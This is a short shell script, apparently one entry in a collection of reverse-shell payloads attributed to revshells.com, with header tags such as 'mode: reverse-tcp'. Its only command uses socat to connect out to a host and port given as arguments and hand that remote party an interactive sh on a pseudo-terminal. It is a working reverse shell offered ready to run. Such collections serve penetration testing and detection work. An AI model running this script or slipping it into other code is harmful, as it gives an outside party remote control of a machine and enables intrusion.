#!/bin/sh
# @file socat-pty.sh
# @brief Socat starts sh in a pseudo-terminal and carries the bytes itself.
# @author Santiago Caicedo
#
# source: revshells.com, socat #2 (TTY)
# mode: reverse-tcp
# needs: socat
# expect: none
# gap: R2

exec socat "TCP:$1:$2" EXEC:'sh -i',pty,stderr,setsid,sigint,sane
